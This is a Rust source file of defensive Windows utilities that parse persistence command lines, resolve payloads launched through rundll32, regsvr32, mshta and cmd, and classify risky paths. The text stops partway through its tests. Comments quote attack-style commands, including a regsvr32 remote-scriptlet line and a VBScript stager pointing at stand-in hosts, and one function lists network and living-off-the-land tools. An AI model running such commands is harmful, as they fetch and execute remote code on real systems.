//! Windows command-line parsing, path normalization, environment variable
//! expansion, and path-risk classification utilities.

use std::collections::BTreeMap;
use std::path::{Path, PathBuf};

/// Parsed executable target and trailing arguments extracted from a Windows
/// command string (registry Run value, service `ImagePath`, task action, etc.).
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct ParsedCommand {
    /// Original raw command string (trimmed).
    pub raw: String,
    /// Primary executable path (normalized and env-expanded).
    pub executable: String,
    /// Optional trailing arguments string.
    pub arguments: Option<String>,
    /// Secondary payload path when launched via a known host binary such as
    /// `rundll32.exe` or `regsvr32.exe`.
    pub hosted_target: Option<String>,
}

/// Environment lookup map used to expand `%VAR%` Windows environment variables
/// deterministically (works on both Windows and non-Windows hosts/tests).
#[derive(Debug, Clone, Default)]
pub struct EnvMap {
    vars: BTreeMap<String, String>,
}

impl EnvMap {
    /// Builds an `EnvMap` populated from the current process environment with
    /// sensible Windows defaults when variables are absent.
    pub fn from_system() -> Self {
        let mut vars = BTreeMap::new();
        for (k, v) in std::env::vars() {
            vars.insert(k.to_ascii_uppercase(), v);
        }
        let sys_root = vars
            .entry("SYSTEMROOT".to_string())
            .or_insert_with(|| r"C:\Windows".to_string())
            .clone();
        vars.entry("WINDIR".to_string()).or_insert(sys_root);
        vars.entry("SYSTEMDRIVE".to_string())
            .or_insert_with(|| "C:".to_string());
        vars.entry("PROGRAMFILES".to_string())
            .or_insert_with(|| r"C:\Program Files".to_string());
        vars.entry("PROGRAMFILES(X86)".to_string())
            .or_insert_with(|| r"C:\Program Files (x86)".to_string());
        vars.entry("PROGRAMDATA".to_string())
            .or_insert_with(|| r"C:\ProgramData".to_string());
        Self { vars }
    }

    /// Builds a clean synthetic Windows environment anchored under a root prefix
    /// (ideal for offline image auditing and unit tests).
    pub fn for_root(root: &Path) -> Self {
        let root_str = root
            .to_string_lossy()
            .trim_end_matches(['/', '\\'])
            .to_string();
        let sep = if cfg!(windows) { "\\" } else { "/" };
        let join = |sub: &str| format!("{root_str}{sep}{sub}");

        let mut vars = BTreeMap::new();
        vars.insert("SYSTEMDRIVE".to_string(), root_str.clone());
        vars.insert("SYSTEMROOT".to_string(), join("Windows"));
        vars.insert("WINDIR".to_string(), join("Windows"));
        vars.insert("PROGRAMFILES".to_string(), join("Program Files"));
        vars.insert("PROGRAMFILES(X86)".to_string(), join("Program Files (x86)"));
        vars.insert("PROGRAMDATA".to_string(), join("ProgramData"));
        vars.insert(
            "APPDATA".to_string(),
            join(&format!("Users{sep}User{sep}AppData{sep}Roaming")),
        );
        vars.insert(
            "LOCALAPPDATA".to_string(),
            join(&format!("Users{sep}User{sep}AppData{sep}Local")),
        );
        vars.insert("USERPROFILE".to_string(), join(&format!("Users{sep}User")));
        Self { vars }
    }

    /// Inserts or overrides a variable (case-insensitive key).
    pub fn insert(&mut self, key: impl AsRef<str>, value: impl Into<String>) {
        self.vars
            .insert(key.as_ref().to_ascii_uppercase(), value.into());
    }

    /// Looks up a variable by case-insensitive name.
    pub fn get(&self, key: &str) -> Option<&str> {
        self.vars.get(&key.to_ascii_uppercase()).map(String::as_str)
    }

    /// Expands `%VAR%` placeholders in `input` using case-insensitive lookup.
    /// Unknown variables are preserved verbatim.
    pub fn expand(&self, input: &str) -> String {
        let bytes = input.as_bytes();
        let mut out = String::with_capacity(input.len());
        let mut i = 0;

        while i < bytes.len() {
            if bytes[i] == b'%' {
                if let Some(rel_end) = input[i + 1..].find('%') {
                    let var_name = &input[i + 1..i + 1 + rel_end];
                    if !var_name.is_empty() {
                        if let Some(val) = self.get(var_name) {
                            out.push_str(val);
                            i += rel_end + 2;
                            continue;
                        }
                    }
                }
            }
            if let Some(ch) = input[i..].chars().next() {
                out.push(ch);
                i += ch.len_utf8();
            } else {
                break;
            }
        }
        out
    }

    /// Returns the configured `%SystemRoot%` value (defaulting to `C:\Windows`).
    pub fn system_root(&self) -> &str {
        self.get("SYSTEMROOT").unwrap_or(r"C:\Windows")
    }
}

/// Strips Windows `RunOnce` execution prefix characters (`!` = defer deletion until
/// after command succeeds; `*` = run in Safe Mode too; both may combine).
pub fn strip_runonce_prefix(value_name: &str) -> (&str, bool, bool) {
    let mut name = value_name;
    let mut defer_delete = false;
    let mut safe_mode = false;

    loop {
        if let Some(rest) = name.strip_prefix('!') {
            defer_delete = true;
            name = rest;
        } else if let Some(rest) = name.strip_prefix('*') {
            safe_mode = true;
            name = rest;
        } else {
            break;
        }
    }
    (name, defer_delete, safe_mode)
}

/// Normalizes Windows NT / Service / relative paths into standard Win32 paths:
/// - `\??\C:\path` -> `C:\path`
/// - `\\?\C:\path` -> `C:\path`
/// - `\SystemRoot\System32\...` -> `<SystemRoot>\System32\...`
/// - `System32\drivers\foo.sys` -> `<SystemRoot>\System32\drivers\foo.sys`
/// - Bare known system binary (e.g., `explorer.exe`) -> `<SystemRoot>\explorer.exe` / `<SystemRoot>\System32\...`
pub fn normalize_windows_path(raw: &str, env: &EnvMap) -> String {
    let trimmed = raw.trim().trim_matches('"').trim();
    if trimmed.is_empty() {
        return String::new();
    }

    let expanded = env.expand(trimmed);
    let cleaned = expanded
        .strip_prefix(r"\??\")
        .or_else(|| expanded.strip_prefix(r"\\?\"))
        .unwrap_or(&expanded);

    let lower = cleaned.to_ascii_lowercase();
    let sys_root = env.system_root().trim_end_matches(['\\', '/']);

    if lower.starts_with(r"\systemroot\") {
        let rest = &cleaned[r"\systemroot\".len()..];
        return format!(r"{sys_root}\{rest}");
    }
    if lower.starts_with("system32\\") || lower.starts_with("syswow64\\") {
        return format!(r"{sys_root}\{cleaned}");
    }

    // Bare executable name with no directory separator -> resolve common Windows system binaries.
    if !cleaned.contains('\\') && !cleaned.contains('/') && !cleaned.contains(':') {
        let bare_lower = cleaned.to_ascii_lowercase();
        if bare_lower == "explorer.exe" || bare_lower == "explorer" {
            return format!(r"{sys_root}\explorer.exe");
        }
        if bare_lower == "powershell" || bare_lower == "powershell.exe" {
            return format!(r"{sys_root}\System32\WindowsPowerShell\v1.0\powershell.exe");
        }
        if bare_lower == "pwsh" || bare_lower == "pwsh.exe" {
            let pf = env
                .get("PROGRAMFILES")
                .unwrap_or(r"C:\Program Files")
                .trim_end_matches(['\\', '/']);
            return format!(r"{pf}\PowerShell\7\pwsh.exe");
        }
        if matches!(
            bare_lower.as_str(),
            "cmd" | "wscript" | "cscript" | "mshta" | "rundll32" | "regsvr32"
        ) {
            return format!(r"{sys_root}\System32\{bare_lower}.exe");
        }
        if matches!(
            extension_lower(&bare_lower).as_deref(),
            Some("exe" | "dll" | "com" | "scr" | "cpl" | "ocx")
        ) {
            return format!(r"{sys_root}\System32\{cleaned}");
        }
    }

    cleaned.to_string()
}

/// Parses a Windows command line into its executable path, arguments, and any
/// hosted DLL/script payload (such as `rundll32.exe target.dll,EntryPoint` or
/// `cmd.exe /c C:\Users\Public\backdoor.bat`).
pub fn parse_command_line(raw: &str, env: &EnvMap) -> ParsedCommand {
    let trimmed = raw.trim();
    if trimmed.is_empty() {
        return ParsedCommand {
            raw: String::new(),
            executable: String::new(),
            arguments: None,
            hosted_target: None,
        };
    }

    let (raw_exe, raw_args) = split_executable_and_args(trimmed);
    let executable = normalize_windows_path(&raw_exe, env);
    let arguments = raw_args
        .map(str::trim)
        .filter(|s| !s.is_empty())
        .map(ToOwned::to_owned);

    let hosted_target = arguments
        .as_deref()
        .and_then(|args| extract_hosted_target(&executable, args, env));

    ParsedCommand {
        raw: trimmed.to_string(),
        executable,
        arguments,
        hosted_target,
    }
}

/// Known bare Windows system/LOLBin command names that frequently appear without `.exe`.
fn is_known_bare_executable(token_lower: &str) -> bool {
    matches!(
        token_lower,
        "cmd"
            | "powershell"
            | "pwsh"
            | "wscript"
            | "cscript"
            | "mshta"
            | "rundll32"
            | "regsvr32"
            | "explorer"
            | "msiexec"
            | "certutil"
            | "bitsadmin"
            | "schtasks"
            | "sc"
            | "net"
            | "netsh"
            | "conhost"
            | "svchost"
            | "control"
            | "forfiles"
            | "pcalua"
            | "odbcconf"
            | "installutil"
            | "regasm"
            | "regsvcs"
            | "msbuild"
            | "cmstp"
            | "hh"
            | "curl"
            | "wget"
    )
}

/// Returns `true` if `candidate` (a prefix ending at a matched extension) clearly crossed
/// an argument boundary (e.g., `cmd /c foo.bat` or `C:\a.bat C:\b.exe`).
fn prefix_contains_arg_boundary(candidate_lower: &str) -> bool {
    // URLs cannot be part of a local executable path prefix.
    if candidate_lower.contains("http://") || candidate_lower.contains("https://") {
        return true;
    }
    // Windows command-line switch after whitespace (e.g., ` /c `, ` /s `).
    if candidate_lower.contains(" /") || candidate_lower.contains("\t/") {
        return true;
    }
    // Whitespace followed by a second drive path (` C:\`) or UNC path (` \\`).
    let bytes = candidate_lower.as_bytes();
    for i in 0..bytes.len() {
        if bytes[i].is_ascii_whitespace() {
            let rest = candidate_lower[i + 1..].trim_start();
            if rest.starts_with(r"\\")
                || (rest.len() >= 3
                    && rest.as_bytes()[0].is_ascii_alphabetic()
                    && rest.as_bytes()[1] == b':'
                    && matches!(rest.as_bytes()[2], b'\\' | b'/'))
            {
                return true;
            }
        }
    }
    // If the first token has no path separator, drive colon, or env `%`, a subsequent ` -`
    // indicates a bare executable with dashed flags (e.g., `tool -f payload.ps1`).
    if let Some(ws) = candidate_lower.find(char::is_whitespace) {
        let first = &candidate_lower[..ws];
        if !first.contains('\\')
            && !first.contains('/')
            && !first.contains(':')
            && !first.contains('%')
            && (candidate_lower[ws..].contains(" -") || candidate_lower[ws..].contains("\t-"))
        {
            return true;
        }
    }
    false
}

/// Splits a command string into `(executable_token, Option<remaining_args>)`,
/// handling quoted executables, bare system executables, and unquoted paths
/// containing spaces (e.g., `C:\Program Files\Vendor\app.exe --quiet`) by
/// selecting the **leftmost** valid extension boundary.
fn split_executable_and_args(cmd: &str) -> (String, Option<&str>) {
    const EXTENSIONS: &[&str] = &[
        ".exe", ".dll", ".sys", ".com", ".bat", ".cmd", ".ps1", ".vbs", ".vbe", ".js", ".jse",
        ".wsf", ".wsh", ".msi", ".msc", ".scr", ".cpl", ".hta", ".pif", ".sct",
    ];

    let trimmed = cmd.trim();
    if let Some(rest) = trimmed.strip_prefix('"') {
        if let Some(end_quote) = rest.find('"') {
            let exe = rest[..end_quote].to_string();
            let tail = rest[end_quote + 1..].trim();
            let args = if tail.is_empty() { None } else { Some(tail) };
            return (exe, args);
        }
        return (rest.to_string(), None);
    }

    // If the first whitespace-delimited token is a known bare Windows command without
    // extension (e.g., `powershell -enc ...`, `cmd /c ...`, `regsvr32 /s ...`), split
    // immediately so extensions in later arguments never get swallowed into `executable`.
    if let Some(ws) = trimmed.find(char::is_whitespace) {
        let first_lower = trimmed[..ws].to_ascii_lowercase();
        if is_known_bare_executable(&first_lower) {
            let exe = trimmed[..ws].to_string();
            let tail = trimmed[ws..].trim();
            let args = if tail.is_empty() { None } else { Some(tail) };
            return (exe, args);
        }
    }

    // Select the leftmost valid executable extension followed by whitespace or end-of-string
    // so `dropper.bat C:\Windows\System32\calc.exe` and `stage.vbs https://evil.com` split at
    // `.bat` / `.vbs` rather than matching `.exe` / `.com` later in the command line.
    let lower = trimmed.to_ascii_lowercase();
    let mut earliest_end: Option<usize> = None;
    for ext in EXTENSIONS {
        let mut search_start = 0;
        while let Some(rel_idx) = lower[search_start..].find(ext) {
            let match_start = search_start + rel_idx;
            let end_idx = match_start + ext.len();
            let after = &trimmed[end_idx..];
            if after.is_empty() || after.starts_with(char::is_whitespace) {
                let has_stem = match_start > 0
                    && !matches!(
                        trimmed.as_bytes()[match_start - 1],
                        b'\\' | b'/' | b' ' | b'\t'
                    );
                if has_stem && !prefix_contains_arg_boundary(&lower[..end_idx]) {
                    earliest_end = Some(match earliest_end {
                        Some(prev) => prev.min(end_idx),
                        None => end_idx,
                    });
                }
                break;
            }
            search_start = end_idx;
        }
    }

    if let Some(end_idx) = earliest_end {
        let exe = trimmed[..end_idx].to_string();
        let tail = trimmed[end_idx..].trim();
        let args = if tail.is_empty() { None } else { Some(tail) };
        return (exe, args);
    }

    // Fallback: split on first whitespace.
    if let Some(ws) = trimmed.find(char::is_whitespace) {
        let exe = trimmed[..ws].to_string();
        let tail = trimmed[ws..].trim();
        let args = if tail.is_empty() { None } else { Some(tail) };
        (exe, args)
    } else {
        (trimmed.to_string(), None)
    }
}

/// Extracts a hosted DLL or script payload path for `rundll32.exe`, `regsvr32.exe`,
/// `wscript.exe`, `cscript.exe`, `mshta.exe`, or `cmd.exe /c` / `/k` when the
/// argument references a local executable, DLL, or script.
fn extract_hosted_target(executable: &str, args: &str, env: &EnvMap) -> Option<String> {
    extract_hosted_target_depth(executable, args, env, 0)
}

fn extract_hosted_target_depth(
    executable: &str,
    args: &str,
    env: &EnvMap,
    depth: u8,
) -> Option<String> {
    if depth > 2 {
        return None;
    }
    let exe_name = file_name_lower(executable);
    match exe_name.as_str() {
        "rundll32.exe" | "rundll32" => {
            let cleaned = args.trim();
            let lower = cleaned.to_ascii_lowercase();
            if lower.starts_with("javascript:") || lower.starts_with("vbscript:") {
                return None;
            }
            // Handle quoted `"C:\path\to\evil.dll",Entry`, unquoted with spaces
            // `C:\Program Files\App\evil.dll,Entry` (split on `,` first!), or space-separated.
            let dll_token = if let Some(rest) = cleaned.strip_prefix('"') {
                rest.split('"').next()?.trim()
            } else if let Some((before_comma, _)) = cleaned.split_once(',') {
                before_comma.trim().trim_matches('"')
            } else {
                let (exe, _) = split_executable_and_args(cleaned);
                let trimmed_exe = exe.trim().trim_matches('"');
                if trimmed_exe.is_empty() {
                    return None;
                }
                return Some(normalize_rundll_target(trimmed_exe, env));
            };
            if dll_token.is_empty()
                || dll_token.to_ascii_lowercase().starts_with("javascript:")
                || dll_token.to_ascii_lowercase().starts_with("vbscript:")
            {
                return None;
            }
            Some(normalize_rundll_target(dll_token, env))
        }
        "regsvr32.exe" | "regsvr32" => {
            // Inspect `/i:` / `-i:` scriptlet/URL payloads BEFORE falling back to the DLL token
            // so `regsvr32 /s /n /u /i:https://evil.test/a.sct scrobj.dll` never resolves to
            // Microsoft-signed `scrobj.dll`.
            let tokens = tokenize_args(args);
            for token in &tokens {
                let lower = token.to_ascii_lowercase();
                if lower.starts_with("/i:") || lower.starts_with("-i:") {
                    let payload = token[3..].trim().trim_matches('"');
                    let payload_lower = payload.to_ascii_lowercase();
                    if payload_lower.starts_with("http://")
                        || payload_lower.starts_with("https://")
                        || payload_lower.starts_with("ftp://")
                    {
                        return None;
                    }
                    if !payload.is_empty() && looks_like_local_file_path(payload) {
                        return Some(normalize_windows_path(payload, env));
                    }
                }
            }
            for token in tokens {
                if token.starts_with('/') || token.starts_with('-') {
                    continue;
                }
                let lower = token.to_ascii_lowercase();
                if lower.starts_with("http://")
                    || lower.starts_with("https://")
                    || lower.starts_with("ftp://")
                {
                    return None;
                }
                return Some(normalize_windows_path(&token, env));
            }
            None
        }
        "wscript.exe" | "wscript" | "cscript.exe" | "cscript" | "mshta.exe" | "mshta" => {
            for token in tokenize_args(args) {
                if token.starts_with('/') || token.starts_with('-') {
                    continue;
                }
                let lower = token.to_ascii_lowercase();
                if lower.starts_with("http://")
                    || lower.starts_with("https://")
                    || lower.starts_with("vbscript:")
                    || lower.starts_with("javascript:")
                    || lower.starts_with("about:")
                {
                    return None;
                }
                return Some(normalize_windows_path(&token, env));
            }
            None
        }
        "cmd.exe" | "cmd" => extract_cmd_payload_target(args, env, depth + 1),
        _ => None,
    }
}

fn normalize_rundll_target(dll_token: &str, env: &EnvMap) -> String {
    if !dll_token.contains('\\')
        && !dll_token.contains('/')
        && !dll_token.contains(':')
        && !dll_token.contains('.')
    {
        normalize_windows_path(&format!("{dll_token}.dll"), env)
    } else {
        normalize_windows_path(dll_token, env)
    }
}

fn looks_like_local_file_path(token: &str) -> bool {
    if token.contains('\\') || token.contains('/') || token.contains(':') || token.contains('%') {
        return true;
    }
    matches!(
        extension_lower(token).as_deref(),
        Some(
            "exe"
                | "dll"
                | "sys"
                | "com"
                | "bat"
                | "cmd"
                | "ps1"
                | "vbs"
                | "vbe"
                | "js"
                | "jse"
                | "wsf"
                | "wsh"
                | "hta"
                | "msi"
                | "scr"
                | "pif"
                | "cpl"
                | "ocx"
                | "sct"
                | "xml"
                | "wsc"
        )
    )
}

/// Extracts the primary local executable or script target from `cmd.exe /c ...` or `/k ...`.
fn extract_cmd_payload_target(args: &str, env: &EnvMap, depth: u8) -> Option<String> {
    let payload = strip_cmd_ck_prefix(args)?;
    let unwrapped = unwrap_cmd_outer_quotes(payload);

    let mut fallback_known_bin: Option<String> = None;

    for raw_seg in split_cmd_chain(unwrapped) {
        let seg = strip_cmd_launchers(raw_seg.trim());
        if seg.is_empty() {
            continue;
        }
        let (raw_exe, raw_args) = split_executable_and_args(seg);
        let exe_trimmed = raw_exe.trim().trim_matches('"');
        if exe_trimmed.is_empty() {
            continue;
        }
        let exe_lower = exe_trimmed.to_ascii_lowercase();
        if exe_lower.starts_with("http://")
            || exe_lower.starts_with("https://")
            || exe_lower.starts_with("ftp://")
        {
            continue;
        }

        let normalized = normalize_windows_path(exe_trimmed, env);
        // If `cmd /c` invokes another host binary (e.g., `rundll32`, `wscript`, `regsvr32`),
        // unwrap one level so the actual payload file is hashed and verified.
        if let Some(sub_args) = raw_args {
            let sub_name = file_name_lower(&normalized);
            if matches!(
                sub_name.as_str(),
                "rundll32.exe" | "regsvr32.exe" | "wscript.exe" | "cscript.exe" | "mshta.exe"
            ) {
                if let Some(inner) =
                    extract_hosted_target_depth(&normalized, sub_args, env, depth + 1)
                {
                    return Some(inner);
                }
            }
        }

        if looks_like_local_file_path(exe_trimmed) {
            return Some(normalized);
        }

        if fallback_known_bin.is_none()
            && matches!(
                exe_lower.as_str(),
                "powershell" | "pwsh" | "wscript" | "cscript" | "mshta" | "rundll32" | "regsvr32"
            )
        {
            fallback_known_bin = Some(normalized);
        }
    }

    fallback_known_bin
}

/// Skips leading `cmd.exe` flags (`/q`, `/d`, `/s`, `/a`, `/u`, `/e:*`, `/f:*`, `/v:*`, `/t:*`)
/// and returns the command payload following `/c` or `/k` (case-insensitive).
fn strip_cmd_ck_prefix(args: &str) -> Option<&str> {
    let mut rest = args.trim_start();
    while let Some(after_slash) = rest.strip_prefix('/') {
        let mut chars = after_slash.chars();
        let flag = chars.next()?;
        let lower_flag = flag.to_ascii_lowercase();
        if lower_flag == 'c' || lower_flag == 'k' {
            let tail = chars.as_str();
            if tail.is_empty() {
                return None;
            }
            // Accept `/c payload`, `/c"payload"`, or `/cC:\payload` (reject e.g. `/copy`).
            let next = tail.chars().next()?;
            if next.is_whitespace() || next == '"' || next == '\\' || next == '%' {
                return Some(tail.trim());
            }
            if tail.len() >= 2 && tail.as_bytes()[1] == b':' {
                return Some(tail.trim());
            }
            return None;
        }
        // Skip other cmd switches (e.g., `/q`, `/d`, `/e:on`, `/v:off`, `/t:0a`).
        let ws = rest.find(char::is_whitespace)?;
        rest = rest[ws..].trim_start();
    }
    None
}

fn unwrap_cmd_outer_quotes(payload: &str) -> &str {
    let trimmed = payload.trim();
    if trimmed.len() >= 2 && trimmed.starts_with('"') && trimmed.ends_with('"') {
        let inner = &trimmed[1..trimmed.len() - 1];
        // Unwrap double-quoted `cmd /c ""C:\Program Files\a.bat" arg"` or outer-quoted
        // command chains like `cmd /c "C:\a.bat && C:\b.exe"`.
        if trimmed.starts_with("\"\"")
            || inner.contains("&&")
            || inner.contains("||")
            || inner.contains('&')
            || inner.contains('|')
            || !inner.contains('"')
        {
            return inner.trim();
        }
    }
    trimmed
}

fn split_cmd_chain(payload: &str) -> Vec<&str> {
    let mut parts = Vec::new();
    let bytes = payload.as_bytes();
    let mut in_quotes = false;
    let mut start = 0;
    let mut i = 0;

    while i < bytes.len() {
        match bytes[i] {
            b'"' => {
                in_quotes = !in_quotes;
                i += 1;
            }
            b'&' | b'|' if !in_quotes => {
                let seg = payload[start..i].trim();
                if !seg.is_empty() {
                    parts.push(seg);
                }
                // Advance past `&&`, `||`, `&`, or `|`.
                if i + 1 < bytes.len() && bytes[i + 1] == bytes[i] {
                    i += 2;
                } else {
                    i += 1;
                }
                start = i;
            }
            _ => i += 1,
        }
    }
    let tail = payload[start..].trim();
    if !tail.is_empty() {
        parts.push(tail);
    }
    parts
}

fn strip_cmd_launchers(mut seg: &str) -> &str {
    seg = seg.trim_start_matches('@').trim();
    loop {
        let lower = seg.to_ascii_lowercase();
        if let Some(rest) = lower.strip_prefix("call ") {
            seg = seg[seg.len() - rest.len()..].trim();
            continue;
        }
        if let Some(rest) = lower.strip_prefix("start ") {
            let mut tail = seg[seg.len() - rest.len()..].trim();
            // Skip `start` flags like `/b`, `/min`, `/max`, `/wait`, `/i`.
            while tail.starts_with('/') {
                if let Some(ws) = tail.find(char::is_whitespace) {
                    tail = tail[ws..].trim();
                } else {
                    break;
                }
            }
            // Skip optional quoted window title `""` when followed by the actual command.
            if let Some(after_q) = tail.strip_prefix('"') {
                if let Some(end_q) = after_q.find('"') {
                    let after_title = after_q[end_q + 1..].trim();
                    if !after_title.is_empty() {
                        let title = &after_q[..end_q];
                        if !looks_like_local_file_path(title) {
                            tail = after_title;
                        }
                    }
                }
            }
            seg = tail;
            continue;
        }
        break;
    }
    seg
}

/// Simple quote-aware argument tokenizer.
pub fn tokenize_args(args: &str) -> Vec<String> {
    let mut tokens = Vec::new();
    let mut current = String::new();
    let mut in_quotes = false;

    for ch in args.chars() {
        match ch {
            '"' => in_quotes = !in_quotes,
            c if c.is_whitespace() && !in_quotes => {
                if !current.is_empty() {
                    tokens.push(std::mem::take(&mut current));
                }
            }
            c => current.push(c),
        }
    }
    if !current.is_empty() {
        tokens.push(current);
    }
    tokens
}

/// Splits comma-separated Winlogon values (such as `Userinit` or `Shell`),
/// preserving quoted commas and trimming whitespace/empty trailing entries.
pub fn split_winlogon_entries(raw: &str) -> Vec<String> {
    let mut items = Vec::new();
    let mut current = String::new();
    let mut in_quotes = false;

    for ch in raw.chars() {
        match ch {
            '"' => {
                in_quotes = !in_quotes;
                current.push(ch);
            }
            ',' if !in_quotes => {
                let item = current.trim().to_string();
                if !item.is_empty() {
                    items.push(item);
                }
                current.clear();
            }
            c => current.push(c),
        }
    }
    let tail = current.trim().to_string();
    if !tail.is_empty() {
        items.push(tail);
    }
    items
}

/// Extracts the lowercase basename of a Windows or Unix file path.
pub fn file_name_lower(path: &str) -> String {
    path.rsplit(['\\', '/'])
        .next()
        .unwrap_or(path)
        .trim_matches('"')
        .to_ascii_lowercase()
}

/// Extracts the lowercase file extension (without leading dot), if present.
pub fn extension_lower(path: &str) -> Option<String> {
    let name = file_name_lower(path);
    let (_, ext) = name.rsplit_once('.')?;
    if ext.is_empty() {
        None
    } else {
        Some(ext.to_string())
    }
}

/// Returns `true` if the path points to a file format that supports Windows
/// Authenticode signatures (PE binaries, MSI installers, and Windows scripts).
pub fn is_authenticode_signable(path: &str) -> bool {
    matches!(
        extension_lower(path).as_deref(),
        Some(
            "exe"
                | "dll"
                | "sys"
                | "ocx"
                | "scr"
                | "cpl"
                | "efi"
                | "drv"
                | "ax"
                | "ime"
                | "tsp"
                | "rll"
                | "mui"
                | "acm"
                | "msi"
                | "msp"
                | "mst"
                | "cab"
                | "cat"
                | "ps1"
                | "psm1"
                | "psd1"
                | "ps1xml"
                | "cdxml"
                | "vbs"
                | "vbe"
                | "js"
                | "jse"
                | "wsf"
                | "wsh"
        )
    )
}

/// Returns `true` if the path uses an executable or script extension that Windows
/// executes natively but which cannot carry an Authenticode signature.
pub fn is_unauthenticode_script_or_exec(path: &str) -> bool {
    matches!(
        extension_lower(path).as_deref(),
        Some("bat" | "cmd" | "hta" | "com" | "pif")
    )
}

/// Checks whether a path resides in a user-writable, temporary, network, or
/// otherwise high-risk directory commonly abused for persistence staging.
pub fn suspicious_path_reason(path: &str) -> Option<&'static str> {
    let norm = path.replace('/', "\\").to_ascii_lowercase();

    if norm.starts_with(r"\\") && !norm.starts_with(r"\\?\") {
        return Some("Executes from a remote UNC network share");
    }
    if norm.contains("::") || has_alternate_data_stream(&norm) {
        return Some("References an NTFS Alternate Data Stream (ADS)");
    }
    if norm.contains(r"\appdata\local\temp\")
        || norm.contains(r"\windows\temp\")
        || norm.contains(r"\temp\")
        || norm.contains(r"\tmp\")
    {
        return Some("Executes from a temporary directory");
    }
    if norm.contains(r"\users\public\") {
        return Some("Executes from the world-writable C:\\Users\\Public directory");
    }
    if norm.contains(r"\$recycle.bin\") || norm.contains(r"\recycler\") {
        return Some("Executes from the Recycle Bin");
    }
    if norm.contains(r"\downloads\") {
        return Some("Executes directly from a user Downloads directory");
    }
    if norm.contains(r"\desktop\") {
        return Some("Executes directly from a user Desktop directory");
    }
    if norm.contains(r"\programdata\")
        && !norm.contains(r"\programdata\microsoft\windows defender\")
    {
        return Some("Executes from the shared ProgramData directory");
    }
    if norm.contains(r"\appdata\roaming\") || norm.contains(r"\appdata\local\") {
        return Some("Executes from a user-writable AppData directory");
    }
    if norm.contains(r"\perflogs\") || norm.contains(r"\windows\tasks\") {
        return Some("Executes from an uncommon system staging directory");
    }

    None
}

/// Detects NTFS Alternate Data Stream syntax such as `C:\file.txt:hidden.exe`
/// while ignoring the drive letter colon at index 1.
fn has_alternate_data_stream(lower_path: &str) -> bool {
    let start = if lower_path.as_bytes().get(1) == Some(&b':') {
        2
    } else {
        0
    };
    lower_path[start..].contains(':')
}

/// Maps a Windows path into an offline root directory when auditing an extracted
/// filesystem image on Windows or non-Windows hosts.
pub fn map_to_offline_root(win_path: &str, offline_root: &Path) -> PathBuf {
    let trimmed = win_path.trim().trim_matches('"');
    let norm_input = trimmed.replace('\\', "/");

    // If the collector or EnvMap::for_root already rooted the path under `offline_root`,
    // strip that prefix once so we never double-prefix (`<root>/<root>/...`).
    let mut stripped_relative: Option<String> = None;
    let mut candidate_roots = vec![offline_root.to_path_buf()];
    if let Ok(canon) = std::fs::canonicalize(offline_root) {
        if canon != offline_root {
            candidate_roots.push(canon);
        }
    }
    for root in &candidate_roots {
        let root_norm = root
            .to_string_lossy()
            .replace('\\', "/")
            .trim_end_matches('/')
            .to_string();
        if !root_norm.is_empty() {
            if norm_input == root_norm {
                stripped_relative = Some(String::new());
                break;
            }
            if let Some(rest) = norm_input.strip_prefix(&root_norm) {
                if let Some(after_sep) = rest.strip_prefix('/') {
                    stripped_relative = Some(after_sep.to_string());
                    break;
                }
            }
        }
    }

    let without_drive = if let Some(ref rel) = stripped_relative {
        rel.as_str()
    } else if trimmed.len() >= 2 && trimmed.as_bytes()[1] == b':' {
        trimmed[2..].trim_start_matches(['\\', '/'])
    } else {
        trimmed.trim_start_matches(['\\', '/'])
    };

    let mut out = offline_root.to_path_buf();
    for part in without_drive.split(['\\', '/']) {
        if !part.is_empty() && part != "." && part != ".." {
            out.push(part);
        }
    }
    out
}

#[cfg(test)]
mod tests {
    use super::*;

    fn test_env() -> EnvMap {
        let mut env = EnvMap::default();
        env.insert("SystemRoot", r"C:\Windows");
        env.insert("ProgramFiles", r"C:\Program Files");
        env.insert("APPDATA", r"C:\Users\Alice\AppData\Roaming");
        env
    }

    #[test]
    fn expands_env_vars_case_insensitively() {
        let env = test_env();
        assert_eq!(
            env.expand(r"%systemroot%\System32\cmd.exe"),
            r"C:\Windows\System32\cmd.exe"
        );
        assert_eq!(env.expand(r"%UNKNOWN%\foo.exe"), r"%UNKNOWN%\foo.exe");
    }

    #[test]
    fn normalizes_nt_and_relative_service_paths() {
        let env = test_env();
        assert_eq!(
            normalize_windows_path(r"\SystemRoot\System32\drivers\afd.sys", &env),
            r"C:\Windows\System32\drivers\afd.sys"
        );
        assert_eq!(
            normalize_windows_path(r"\??\C:\ProgramData\evil.sys", &env),
            r"C:\ProgramData\evil.sys"
        );
        assert_eq!(
            normalize_windows_path(r"system32\svchost.exe", &env),
            r"C:\Windows\system32\svchost.exe"
        );
        assert_eq!(
            normalize_windows_path("explorer.exe", &env),
            r"C:\Windows\explorer.exe"
        );
    }

    #[test]
    fn parses_quoted_and_unquoted_command_lines() {
        let env = test_env();

        let p1 = parse_command_line(
            r#""%ProgramFiles%\Contoso App\agent.exe" --daemon -v"#,
            &env,
        );
        assert_eq!(p1.executable, r"C:\Program Files\Contoso App\agent.exe");
        assert_eq!(p1.arguments.as_deref(), Some("--daemon -v"));
        assert!(p1.hosted_target.is_none());

        let p2 = parse_command_line(r"C:\Program Files\Vendor Tool\svc.exe /run", &env);
        assert_eq!(p2.executable, r"C:\Program Files\Vendor Tool\svc.exe");
        assert_eq!(p2.arguments.as_deref(), Some("/run"));

        let p3 = parse_command_line(
            r#"rundll32.exe "C:\Users\Public\loader.dll",DllRegisterServer"#,
            &env,
        );
        assert_eq!(p3.executable, r"C:\Windows\System32\rundll32.exe");
        assert_eq!(
            p3.hosted_target.as_deref(),
            Some(r"C:\Users\Public\loader.dll")
        );
    }

    #[test]
    fn strips_runonce_prefixes() {
        assert_eq!(strip_runonce_prefix("!Updater"), ("Updater", true, false));
        assert_eq!(strip_runonce_prefix("*!SafeTask"), ("SafeTask", true, true));
        assert_eq!(strip_runonce_prefix("Plain"), ("Plain", false, false));
    }

    #[test]
    fn splits_winlogon_comma_lists() {
        let items = split_winlogon_entries(
            r#"C:\Windows\system32\userinit.exe, "C:\Users\Public\a,b.exe", C:\Temp\extra.exe,"#,
        );
        assert_eq!(
            items,
            vec![
                r"C:\Windows\system32\userinit.exe",
                r#""C:\Users\Public\a,b.exe""#,
                r"C:\Temp\extra.exe",
            ]
        );
    }

    #[test]
    fn classifies_suspicious_paths() {
        assert!(suspicious_path_reason(r"C:\Users\Public\dropper.exe").is_some());
        assert!(suspicious_path_reason(r"C:\Windows\Temp\run.bat").is_some());
